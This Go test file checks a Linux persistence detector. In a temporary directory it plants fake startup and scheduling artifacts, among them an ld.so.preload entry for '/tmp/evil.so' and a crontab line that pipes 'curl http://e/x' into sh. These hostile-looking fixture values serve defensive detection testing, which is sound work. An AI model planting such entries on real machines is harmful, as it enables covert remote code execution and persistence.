package linux

import (
	"os"
	"path/filepath"
	"testing"
)

func write(t *testing.T, root, p, c string) {
	t.Helper()
	full := filepath.Join(root, p)
	if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(full, []byte(c), 0o644); err != nil {
		t.Fatal(err)
	}
}

func TestExtraPersistence(t *testing.T) {
	root := t.TempDir()
	old := fsRoot
	fsRoot = root
	defer func() { fsRoot = old }()

	write(t, root, "/etc/ld.so.preload", "# c\n/tmp/evil.so\n")
	write(t, root, "/etc/rc.local", "#!/bin/sh\nnohup /tmp/x &\nexit 0\n")
	write(t, root, "/etc/profile.d/a.sh", "echo hi\n")
	write(t, root, "/home/bob/.config/systemd/user/u.service", "[Service]\nExecStart=/home/bob/.x/run\n")
	write(t, root, "/etc/systemd/system/t.timer", "[Timer]\nOnCalendar=daily\nUnit=t.service\n")
	write(t, root, "/var/spool/cron/crontabs/bob", "MAILTO=x\n*/5 * * * * curl http://e/x|sh\n@reboot /tmp/y\n")

	items := extraStartupItems()
	got := map[string]string{}
	for _, it := range items {
		got[it.ID] = it.Command
	}
	for id, cmd := range map[string]string{
		"PERSIST:/etc/ld.so.preload":                       "/tmp/evil.so",
		"PERSIST:/etc/rc.local":                            "nohup /tmp/x &",
		"PERSIST:/home/bob/.config/systemd/user/u.service": "/home/bob/.x/run",
	} {
		if got[id] != cmd {
			t.Errorf("%s = %q, want %q (all: %v)", id, got[id], cmd, got)
		}
	}
	if _, ok := got["PERSIST:/etc/profile.d/a.sh"]; !ok {
		t.Error("profile.d script missing")
	}
	tasks := extraScheduledTasks()
	var timer, cron, reboot bool
	for _, tk := range tasks {
		switch {
		case tk.Name == "t.timer" && tk.Trigger == "daily" && tk.Command == "t.service":
			timer = true
		case tk.Author == "bob" && tk.Trigger == "*/5 * * * *":
			cron = true
		case tk.Trigger == "@reboot" && tk.Command == "/tmp/y":
			reboot = true
		}
	}
	if !timer || !cron || !reboot {
		t.Errorf("timer=%v cron=%v reboot=%v tasks=%+v", timer, cron, reboot, tasks)
	}
}
